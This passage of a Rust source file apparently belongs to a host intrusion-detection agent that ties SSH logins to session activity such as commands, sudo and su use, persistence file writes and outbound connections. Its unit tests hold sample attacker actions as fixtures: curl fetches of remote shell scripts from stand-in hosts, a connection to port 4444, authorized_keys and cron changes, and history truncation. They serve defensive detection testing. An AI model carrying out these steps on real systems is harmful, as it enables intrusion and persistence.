}

/// A connection made by `pid` (only where a sensor reports it)
pub fn on_connect(ts_ns: i64, pid: i32, ip: &str, port: u16) {
    if OPEN.load(Ordering::Relaxed) == 0 || !active() {
        return;
    }
    let ses = crate::proctable::get(pid, None).or_else(|| crate::proctable::recall(pid)).map(|e| e.ses).unwrap_or(0);
    with(|t| t.net(ts_ns, pid, ses, ip, port, &parent_of));
}

/// Look for the sshd session process of a login: a child of the monitor whose command line begins with `sshd` and names `user@tty`
/// (`sshd: alice@pts/0`, `sshd-session: alice@notty`). Reads `/proc` (one scan; only while a login waits).
pub fn scan_session_process(monitor: i32) -> Option<Resolved> {
    let rd = std::fs::read_dir("/proc").ok()?;
    for e in rd.flatten().take(100_000) {
        let Ok(pid) = e.file_name().to_string_lossy().parse::<i32>() else { continue };
        let Ok(stat) = std::fs::read_to_string(format!("/proc/{pid}/stat")) else { continue };
        let Some(r) = stat.rfind(')') else { continue };
        let ppid: i32 = stat.get(r + 2..).and_then(|x| x.split_whitespace().nth(1)).and_then(|x| x.parse().ok()).unwrap_or(0);
        if ppid != monitor {
            continue;
        }
        let Ok(cl) = std::fs::read(format!("/proc/{pid}/cmdline")) else { continue };
        let cl = String::from_utf8_lossy(&cl).replace('\0', " ");
        if !cl.starts_with("sshd") {
            continue;
        }
        // `sshd: alice@pts/0` / `sshd-session: alice@notty`
        let Some(at) = cl.split_whitespace().find(|w| w.contains('@')) else { continue };
        let tty = at.split_once('@').map(|(_, t)| t).unwrap_or("");
        let tty = if tty == "notty" { "" } else { tty };
        let user = at.split_once('@').map(|(u, _)| u).unwrap_or("").to_string();
        let (ses, auid) = audit_ids(pid);
        return Some(Resolved { leader: pid, user, ses, auid, tty: tty.chars().take(16).collect() });
    }
    None
}

/// One step of the session thread (about once a second): find the session processes of waiting logins, end vanished sessions
/// (every 20th step; the thread steps about 4 times a second), return what is due (login updates, reports, ends)
pub fn tick(step: u64) -> Vec<Out> {
    let m = mode();
    if m == Mode::Off {
        // switched off while running: forget everything
        if OPEN.load(Ordering::Relaxed) != 0 || TRACKED.load(Ordering::Relaxed) != 0 {
            *TRACKER.lock().unwrap_or_else(|e| e.into_inner()) = None;
            OPEN.store(0, Ordering::Relaxed);
        }
        return Vec::new();
    }
    // at most 2 /proc scans per step (4 steps a second), each login with a backoff
    let waiting = with(|t| t.due_pids(2));
    for pid in waiting {
        if let Some(r) = scan_session_process(pid) {
            with(|t| t.resolved(pid, Some(r)));
        }
    }
    if step.is_multiple_of(20) && OPEN.load(Ordering::Relaxed) > 0 {
        with(|t| t.sweep(&|pid| std::path::Path::new(&format!("/proc/{pid}")).exists(), now_ns()));
    }
    with(|t| t.tick(m))
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::HashMap;

    fn entry(pid: i32, ppid: i32, ses: u32, exe: &str, cmd: &str) -> Entry {
        Entry { pid, ppid, ses, auid: if ses != 0 { 1000 } else { 0 }, comm: base(exe).into(), exe: exe.into(), cmdline: cmd.into(), uid: Some(1000), euid: Some(1000), ..Default::default() }
    }

    fn no_parent(_: i32) -> Option<i32> {
        None
    }

    fn open(t: &mut Tracker, monitor: i32, leader: i32, ses: u32, user: &str) {
        t.login(1_000, monitor, user, "203.0.113.7", "publickey", 5555);
        t.resolved(monitor, Some(Resolved { leader, user: user.into(), ses, auid: if ses != 0 { 1000 } else { UNSET }, tty: "pts/0".into() }));
    }

    #[test]
    fn starts_before_the_login_line_belong_to_the_session() {
        // B2: a fast script (`sudo id; curl | sh`) has run before the journal delivers the login line: no session is open, no login is waiting
        let mut t = Tracker::default();
        t.exec(&entry(300, 301, 9, "/usr/bin/sudo", "sudo -n id"), &no_parent);
        t.exec(&entry(302, 301, 9, "/usr/bin/curl", "curl -s http://198.51.100.9/x.sh"), &no_parent);
        t.exec(&entry(303, 1, 0, "/usr/bin/ls", "ls"), &no_parent);
        open(&mut t, 100, 101, 9, "alice");
        let a = t.actions_of(9);
        assert_eq!(a.iter().map(|a| a.kind).collect::<Vec<_>>(), vec!["sudo", "exec"]);
        let out = t.tick(Mode::Notable);
        assert!(out.iter().any(|o| matches!(o, Out::Report(r) if r.actions.len() == 2)), "sudo + curl: reported");
    }

    #[test]
    fn early_overflow_marks_the_session_incomplete() {
        let mut t = Tracker::default();
        for i in 0..(EARLY_MAX as i32 + 5) {
            t.exec(&entry(1000 + i, 1, 30 + (i % 3) as u32, "/usr/bin/ls", "ls"), &no_parent);
        }
        open(&mut t, 100, 101, 31, "alice");
        let _ = t.tick(Mode::Full);
        t.exited(100, 9_000);
        t.age_closed(2);
        let out = t.tick(Mode::Full);
        let r = out.iter().find_map(|o| if let Out::Report(r) = o { Some(r) } else { None }).expect("report");
        assert!(!r.actions_complete, "a start may have been lost: lower bound");
    }

    #[test]
    fn the_same_login_line_twice_opens_one_session() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.exited(100, 9_000);
        t.age_closed(10);
        let _ = t.tick(Mode::Full);
        let _ = t.tick(Mode::Full);
        t.login(2_000, 100, "alice", "203.0.113.7", "publickey", 5555);
        assert!(t.pending_pids().is_empty(), "the second delivery of the same login is ignored");
    }

    #[test]
    fn search_backs_off_and_is_limited() {
        let mut t = Tracker::default();
        for pid in [500, 501, 502] {
            t.login(1_000, pid, "alice", "203.0.113.7", "publickey", 1);
        }
        assert_eq!(t.due_pids(2), vec![500, 501], "at most two scans per step");
        assert_eq!(t.due_pids(2), vec![502], "the others wait for their backoff");
        assert!(t.due_pids(2).is_empty(), "nobody is due right after a search");
        t.pending[0].next_scan = Instant::now();
        assert_eq!(t.due_pids(2), vec![500]);
        assert_eq!(t.pending[0].tries, 2);
    }

    #[test]
    fn state_json_names_the_reasons() {
        set_central("full");
        set_local(true);
        let j = state_json();
        assert_eq!((j["mode"].as_str(), j["central"].as_str(), j["local_allowed"].as_bool()), (Some("full"), Some("full"), Some(true)));
        set_local(false);
        let j = state_json();
        assert_eq!((j["mode"].as_str(), j["central"].as_str(), j["local_allowed"].as_bool()), (Some("off"), Some("full"), Some(false)));
        set_local(true);
        set_central("off");
    }

    #[test]
    fn mode_switches() {
        assert_eq!([mode_of("off"), mode_of("notable"), mode_of("full"), mode_of(""), mode_of("x")], [Mode::Off, Mode::Notable, Mode::Full, Mode::Off, Mode::Off]);
        set_central("full");
        assert_eq!(mode(), Mode::Full);
        set_local(false);
        assert_eq!(mode(), Mode::Off, "the local key wins");
        set_local(true);
        set_central("garbage");
        assert_eq!(mode(), Mode::Off, "unknown value = off");
        assert!(!active());
    }

    #[test]
    fn audit_session_collects_actions_and_ends() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        // the open update of the login carries the audit data and is no new login (count 0)
        let out = t.tick(Mode::Full);
        let Some(Out::Login(l)) = out.first() else { panic!("no login update") };
        assert_eq!((l.ses, l.auid, l.tty.as_str(), l.count, l.close_ts_ns, l.session_pid, l.success), (7, 1000, "pts/0", 0, 0, 100, true));
        assert_eq!(l.boot_id.len(), boot_id().len());
        // programs of the session (any ancestry: the audit id decides), a program of another session and one without is ignored
        t.exec(&entry(200, 1, 7, "/usr/bin/ls", "ls -la"), &no_parent);
        t.exec(&entry(201, 1, 7, "/usr/bin/sudo", "sudo -u www-data id"), &no_parent);
        t.exec(&entry(202, 1, 8, "/usr/bin/ls", "ls"), &no_parent);
        t.exec(&entry(203, 1, 0, "/usr/bin/ls", "ls"), &no_parent);
        t.exec(&entry(204, 101, 7, "/usr/sbin/sshd", "sshd: alice@pts/0"), &no_parent);
        let a = t.actions_of(7);
        assert_eq!(a.iter().map(|a| (a.kind, a.sub.as_str())).collect::<Vec<_>>(), vec![("exec", ""), ("sudo", "www-data")]);
        let out = t.tick(Mode::Notable);
        let Some(Out::Report(r)) = out.iter().find(|o| matches!(o, Out::Report(_))) else { panic!("sudo makes the session notable: no report") };
        assert_eq!((r.ses, r.r#match.as_str(), r.conf, r.r#final, r.actions.len(), r.login_pid, r.src_user.as_str()), (7, "audit_id", 95, false, 2, 100, "alice"));
        assert!(r.actions_complete);
        // the end
        t.exited(100, 9_000);
        t.age_closed(2);
        let out = t.tick(Mode::Notable);
        let end = out.iter().find_map(|o| if let Out::Login(l) = o { Some(l) } else { None }).expect("end event");
        assert_eq!((end.ses, end.count, end.success, end.end_reason.as_str()), (7, 0, true, "exit"));
        assert!(end.close_ts_ns > 0);
        let fin = out.iter().find_map(|o| if let Out::Report(r) = o { Some(r) } else { None }).expect("final report");
        assert!(fin.r#final && fin.end_ts_ns == 9_000 && fin.actions.len() == 2);
        // the final report is sent once; afterwards the closed session is dropped from memory
        t.age_closed(10);
        assert!(t.tick(Mode::Notable).is_empty());
        assert_eq!(t.open_count(), 0);
    }

    #[test]
    fn notable_filter_sends_only_interesting_sessions() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.exec(&entry(200, 1, 7, "/usr/bin/ls", "ls"), &no_parent);
        t.exec(&entry(201, 1, 7, "/usr/bin/vim", "vim x"), &no_parent);
        let _ = t.tick(Mode::Notable);
        assert!(t.tick(Mode::Notable).iter().all(|o| !matches!(o, Out::Report(_))), "ordinary programs only: nothing is reported in `notable`");
        // `full` reports it
        t.sessions[0].last_report = None;
        assert!(t.tick(Mode::Full).iter().any(|o| matches!(o, Out::Report(_))));
        // a downloader makes it notable
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.exec(&entry(200, 1, 7, "/usr/bin/curl", "curl -fsSL http://x.example/a.sh -o /tmp/a.sh"), &no_parent);
        assert!(t.tick(Mode::Notable).iter().any(|o| matches!(o, Out::Report(_))));
        // a root login is notable from the start
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "root");
        t.exec(&entry(200, 1, 7, "/usr/bin/ls", "ls"), &no_parent);
        assert!(t.tick(Mode::Notable).iter().any(|o| matches!(o, Out::Report(_))));
    }

    #[test]
    fn ppid_fallback_without_audit_id() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 0, "bob");
        // 101 = leader; 150 = login shell (child), 160 = its child; the lookup comes from the process table
        let parents: HashMap<i32, i32> = [(150, 101), (160, 150), (999, 1)].into_iter().collect();
        let par = move |p: i32| parents.get(&p).copied();
        t.exec(&entry(160, 150, 0, "/usr/bin/id", "id"), &par);
        t.exec(&entry(999, 1, 0, "/usr/bin/id", "id"), &par); // orphan: not found (documented limit)
        t.exec(&entry(170, 1, 0, "/usr/bin/id", "id"), &no_parent);
        let a = t.actions_of(0);
        assert_eq!(a.len(), 1);
        assert_eq!((a[0].pid, a[0].flags & 8), (160, 8), "inferred");
        let r = t.tick(Mode::Full).into_iter().find_map(|o| if let Out::Report(r) = o { Some(r) } else { None }).expect("report");
        assert_eq!((r.r#match.as_str(), r.conf, r.ses, r.actions_complete), ("ppid", 70, 0, false));
    }

    #[test]
    fn no_session_without_a_seen_login_and_no_duplicates() {
        let mut t = Tracker::default();
        // processes with an audit id but no tracked login are nobody's actions
        t.exec(&entry(200, 1, 7, "/usr/bin/ls", "ls"), &no_parent);
        assert!(t.actions_of(7).is_empty());
        t.login(0, 1, "x", "198.51.100.1", "password", 1); // pid 1 is never a monitor
        assert!(t.pending_pids().is_empty());
        t.login(0, 100, "alice", "198.51.100.1", "password", 1);
        t.login(0, 100, "alice", "198.51.100.1", "password", 1);
        assert_eq!(t.pending_pids(), vec![100]);
        t.resolved(100, Some(Resolved { leader: 101, user: "alice".into(), ses: 7, auid: 1000, tty: "pts/1".into() }));
        t.login(0, 102, "alice", "198.51.100.1", "password", 1);
        t.resolved(102, Some(Resolved { leader: 103, user: "alice".into(), ses: 7, auid: 1000, tty: "pts/1".into() }));
        assert_eq!(t.open_count(), 1, "the same audit session is tracked once");
        // not found within the waiting time: the monitor is the leader, match ppid, tty unknown
        let mut t = Tracker::default();
        t.login(0, 300, "carol", "198.51.100.1", "publickey", 1);
        t.resolved(300, None);
        assert_eq!(t.pending_pids(), vec![300], "still waiting");
        t.age_pending(20);
        let _ = t.tick(Mode::Full);
        assert!(t.pending_pids().is_empty());
        assert_eq!(t.open_count(), 1);
    }

    #[test]
    fn programs_that_ran_before_the_session_process_was_found_are_added() {
        let mut t = Tracker::default();
        t.login(1_000, 100, "alice", "198.51.100.7", "publickey", 22);
        // the script's first commands run at once, before the search for the sshd session process succeeded
        t.exec(&entry(200, 1, 7, "/usr/bin/id", "id"), &no_parent);
        t.exec(&entry(201, 1, 9, "/usr/bin/ls", "ls"), &no_parent); // another audit session: stays unassigned
        t.exec(&entry(202, 101, 7, "/usr/sbin/sshd", "sshd: alice@notty"), &no_parent);
        assert!(t.actions_of(7).is_empty());
        t.resolved(100, Some(Resolved { leader: 101, user: "alice".into(), ses: 7, auid: 1000, tty: String::new() }));
        let a = t.actions_of(7);
        assert_eq!(a.iter().map(|a| a.cmd.as_str()).collect::<Vec<_>>(), vec!["id"], "the early program is in, the sshd process and the stranger are not");
        // 0.9.21 (B2): also without a waiting login the start of an audit session is kept for a while (the log line may come late); without an audit session nothing is kept
        let mut t = Tracker::default();
        t.exec(&entry(300, 1, 7, "/usr/bin/id", "id"), &no_parent);
        assert_eq!(t.early.len(), 1);
        t.exec(&entry(301, 1, 0, "/usr/bin/id", "id"), &no_parent);
        assert_eq!(t.early.len(), 1);
    }

    #[test]
    fn a_session_process_of_another_user_is_not_adopted() {
        let mut t = Tracker::default();
        t.login(0, 100, "alice", "198.51.100.1", "password", 1);
        t.age_pending(20);
        t.resolved(100, Some(Resolved { leader: 101, user: "mallory".into(), ses: 7, auid: 1000, tty: "pts/1".into() }));
        assert_eq!(t.open_count(), 1);
        assert!(t.actions_of(7).is_empty());
        t.exec(&entry(200, 1, 7, "/usr/bin/id", "id"), &no_parent);
        assert!(t.actions_of(7).is_empty(), "no audit session was adopted, the session is a ppid session");
    }

    #[test]
    fn files_persistence_and_cleanup() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.file(10, 300, 7, "/home/alice/.ssh/authorized_keys", "modify", &no_parent);
        t.file(11, 301, 7, "/etc/cron.d/x", "create", &no_parent);
        t.file(12, 302, 7, "/home/alice/.bash_history", "truncate", &no_parent);
        t.file(13, 303, 7, "/var/www/html/x.php", "create", &no_parent);
        t.file(14, 304, 99, "/etc/passwd", "modify", &no_parent); // another session: ignored
        let a = t.actions_of(7);
        assert_eq!(
            a.iter().map(|a| (a.kind, a.sub.as_str())).collect::<Vec<_>>(),
            vec![("persist", "authorized_keys"), ("persist", "cron"), ("file", "cleanup"), ("file", "create")]
        );
        assert_eq!(persist_kind("/etc/systemd/system/x.service"), Some("systemd"));
        assert_eq!(persist_kind("/home/a/.config/systemd/user/x.service"), Some("systemd"));
        assert_eq!(persist_kind("/etc/profile.d/x.sh"), Some("shell_rc"));
        assert_eq!(persist_kind("/etc/rc.local"), Some("rc_local"));
        assert_eq!(persist_kind("/tmp/x"), None);
        t.net(15, 400, 7, "198.51.100.9", 4444, &no_parent);
        assert_eq!(t.actions_of(7).last().map(|a| (a.kind, a.target.as_str())), Some(("net", "198.51.100.9:4444")));
        // file actions that are no persistence are bounded per session
        for i in 0..150 {
            t.file(20 + i, 300, 7, &format!("/srv/x{i}"), "modify", &no_parent);
        }
        assert!(t.actions_of(7).len() < 120);
    }

    #[test]
    fn command_lines_are_scrubbed_and_bounded() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.exec(&entry(200, 1, 7, "/usr/bin/mysql", "mysql -u root -pSuperSecret123 -e 'select 1'"), &no_parent);
        t.exec(&entry(201, 1, 7, "/usr/bin/echo", &format!("echo {}", "a".repeat(2000))), &no_parent);
        let a = t.actions_of(7);
        assert!(!a[0].cmd.contains("SuperSecret123"), "{}", a[0].cmd);
        assert_eq!(a[0].flags & 2, 2, "redacted flag");
        assert!(a[1].cmd.chars().count() <= 512);
    }

    #[test]
    fn limits_drop_and_mark_incomplete() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        for i in 0..1500 {
            t.exec(&entry(1000 + i, 1, 7, "/usr/bin/true", "true"), &no_parent);
        }
        assert_eq!(t.actions_of(7).len(), MAX_ACTIONS);
        t.sessions[0].notable = true;
        let r = t.tick(Mode::Full).into_iter().find_map(|o| if let Out::Report(r) = o { Some(r) } else { None }).unwrap();
        // 1000 actions are kept in memory; the 32 KB limit of the report cuts further (about 650 short ones): nothing is lost silently
        assert_eq!(r.actions.len() as u32 + r.dropped, 1500);
        assert!(r.actions.len() <= MAX_ACTIONS && r.dropped >= 500 && !r.actions_complete);
        // the 32 KB limit: long commands are cut at the end and counted as dropped
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        for i in 0..400 {
            t.exec(&entry(1000 + i, 1, 7, "/usr/bin/echo", &format!("echo {}", "ls ".repeat(165))), &no_parent);
        }
        let r = t.tick(Mode::Full).into_iter().find_map(|o| if let Out::Report(r) = o { Some(r) } else { None }).unwrap();
        use prost::Message;
        assert!(r.encoded_len() <= MAX_REPORT_BYTES, "{}", r.encoded_len());
        assert!(r.dropped > 0 && !r.actions_complete);
        // at most 60 reports per hour; the final one may go beyond
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.sessions[0].notable = true;
        let mut sent = 0;
        for i in 0..100 {
            t.exec(&entry(5000 + i, 1, 7, "/usr/bin/id", "id"), &no_parent);
            t.sessions[0].last_report = None;
            sent += t.tick(Mode::Full).iter().filter(|o| matches!(o, Out::Report(_))).count();
        }
        assert_eq!(sent, MAX_REPORTS_PER_HOUR);
        t.exited(100, 5);
        t.age_closed(2);
        assert!(t.tick(Mode::Full).iter().any(|o| matches!(o, Out::Report(r) if r.r#final)), "the final report goes over the limit");
    }

    #[test]
    fn vanished_sessions_end_as_unknown() {
        let mut t = Tracker::default();
        open(&mut t, 100, 101, 7, "alice");
        t.sweep(&|_| true, 5);
        assert_eq!(t.open_count(), 1);
        t.sweep(&|_| false, 6);
        assert_eq!(t.open_count(), 0);
        t.age_closed(2);
        let out = t.tick(Mode::Notable);
        assert!(out.iter().any(|o| matches!(o, Out::Login(l) if l.end_reason == "unknown")));
    }

    #[test]
    fn privilege_commands() {
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -u www-data id"), Some(("sudo", "www-data".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo --user=bob ls"), Some(("sudo", "bob".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -i"), Some(("sudo", "root".into())));
        assert_eq!(priv_kind("/bin/su", "su - postgres"), Some(("su", "postgres".into())));
        assert_eq!(priv_kind("/bin/su", "su"), Some(("su", "root".into())));
        assert_eq!(priv_kind("/bin/su", "su -s /bin/sh bob -c sleep"), Some(("su", "bob".into())));
        assert_eq!(priv_kind("/bin/su", "su -c id -- postgres"), Some(("su", "postgres".into())));
        // the target user is read only up to the command and must look like a user name (a stray `-u` of the command is no target)
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo curl -u admin:Geheim123 https://x"), Some(("sudo", "root".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -u bob id"), Some(("sudo", "bob".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -ubob id"), Some(("sudo", "bob".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -E -u deploy bash -c 'curl -u a:b x'"), Some(("sudo", "deploy".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -- su -s /bin/sh bob"), Some(("sudo", "root".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo mysql -u app"), Some(("sudo", "root".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -u admin:Geheim123 id"), Some(("sudo", String::new())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo -u #1000 id"), Some(("sudo", "#1000".into())));
        assert_eq!(priv_kind("/usr/bin/sudo", "sudo --user bob id"), Some(("sudo", "bob".into())));
        assert_eq!(priv_kind("/bin/su", "su - alice"), Some(("su", "alice".into())));
        assert_eq!(priv_kind("/bin/su", "su -s /bin/sh bob"), Some(("su", "bob".into())));
        assert_eq!(priv_kind("/bin/su", "su -c curl -u a:Geheim"), Some(("su", String::new())));
        assert_eq!(priv_kind("/bin/su", "su <img>"), Some(("su", String::new())));
        assert_eq!(priv_kind("/usr/bin/ls", "ls"), None);
    }
}
